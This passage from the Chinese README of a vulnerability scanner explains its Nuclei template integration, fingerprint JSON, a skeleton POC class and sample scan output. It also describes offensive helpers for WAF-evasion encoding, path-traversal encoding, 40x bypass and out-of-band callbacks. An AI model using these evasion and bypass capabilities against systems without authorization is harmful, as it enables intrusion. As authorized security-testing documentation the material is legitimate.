python scanner.py -t http://target.com --nuclei-templates nuclei-templates --nuclei-max 500 --skip-poc CVE-2024-XXXX,tech-detect

# 只跑指定模板
python scanner.py -t http://target.com --nuclei-templates nuclei-templates --only-poc CVE-2024-XXXX
```

### 架构集成

- **VulnScan**：`_build_pocs()` 中自动发现并加载 Nuclei 模板，与原生 POC 统一调度
- **ScannerEngine**：新增 `nuclei_templates_dir` 和 `nuclei_max_templates` 参数
- **CLI**：新增 `--nuclei-templates` 和 `--nuclei-max` 参数
- **日志**：命中结果以 `漏洞扫描(Nuclei)` 模块记录，包含模板ID、matcher名称、提取数据

## 指纹库扩展

指纹数据存储在 `data/fingerprints.json`，新增指纹只需编辑 JSON，无需修改代码：

```json
{
  "favicon_hash": {
    "thinkphp": [-532394952, 123456789]
  },
  "keyword": {
    "body": {
      "致远OA": ["seeyon", "致远互联"],
      "泛微OA": ["wui", "ecology"]
    },
    "header": {
      "Apache": ["Apache"],
      "Nginx": ["nginx"]
    }
  }
}
```

## POC 开发

新增 POC 只需两步：

**1. 创建 POC 文件** `modules/poc/my_poc.py`：

```python
from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH

class MyPOCPOC(BasePOC):
    name = "我的漏洞检测"
    severity = SEVERITY_HIGH
    category = "业务安全"

    async def check(self):
        # 推荐：使用插入点自动发现
        points = await self.discover_insertion_points()
        if points:
            return await self._check_with_points(points)
        # 回退：传统硬编码参数
        return await self._check_legacy()

    async def _check_with_points(self, points):
        for point in points:
            new_url, kwargs = point.inject("payload")
            resp = await self.http.request(
                point.method, new_url, use_cache=False, **kwargs,
            )
            if resp and "vulnerable" in resp.get("text", ""):
                self.logger.add_result(ScanResult(
                    module="漏洞扫描", name=self.name,
                    severity=self.severity, target=new_url,
                    detail="发现漏洞",
                    evidence="响应内容...",
                    solution="修复建议...",
                ))
                return True
        return None

    async def _check_legacy(self):
        url = f"{self.target.url}/api/endpoint"
        resp = await self.http.get(url)
        if resp and "vulnerable" in resp.get("text", ""):
            self.logger.add_result(ScanResult(
                module="漏洞扫描", name=self.name,
                severity=self.severity, target=url,
                detail="发现漏洞",
                evidence="响应内容...",
                solution="修复建议...",
            ))
            return True
        return None
```

**2. 无需手动注册** —— 将文件放入 `modules/poc/` 即可自动发现（`VulnScan._auto_discover_pocs()` 会自动导入）。

POC 类必须继承 `BasePOC` 并实现 `async def check(self)` 方法。

### POC 内置能力

| 方法 | 说明 |
|------|------|
| `self.encode_payload(payload)` | Ghost Bits 编码，返回变体列表 |
| `self.encode_path_traversal(path)` | 路径穿越专用编码，返回变体列表 |
| `self.bypass_40x(url)` | 40x 状态码绕过，返回成功响应或 None |
| `self.discover_insertion_points()` | 自动发现所有注入点 |
| `self.get_params(defaults)` | 合并爬虫发现的参数和默认参数 |
| `self.http.oob` | OOB 反连平台实例（需 `--oob` 启用） |
| `self.http.waf_detected` | WAF 检测结果，为 True 时自动启用编码绕过 |

## 输出示例

```
扫描目标: 1 个
加载模块: info, asset, vuln, crawl
--------------------------------------------------
[目标] http://example.com
  [子域名] 目标: example.com
  [子域名] 共发现 3 个子域名
  [爬虫] 启动，最大深度=3，最大URL数=500
  [爬虫] 目录 42 个，文件 18 个，API 7 个
  [爬虫] 完成，发现 156 个URL
  [信息收集] 技术指纹识别 → Apache, PHP
  [信息收集] CMS识别 → WordPress
  [漏洞扫描] 加载 108 个POC
  [漏洞扫描] 加载 108 个POC → https://example.com/api/user?id=1
--------------------------------------------------
扫描完成. 结果: 严重0 高危1 中危2 低危3 信息8
[+] 报告已保存: C:\...\scan_report.html
```

## 免责声明

本工具仅用于 **已获得授权** 的安全测试。任何未授权的扫描行为由使用者自行承担法律责任。
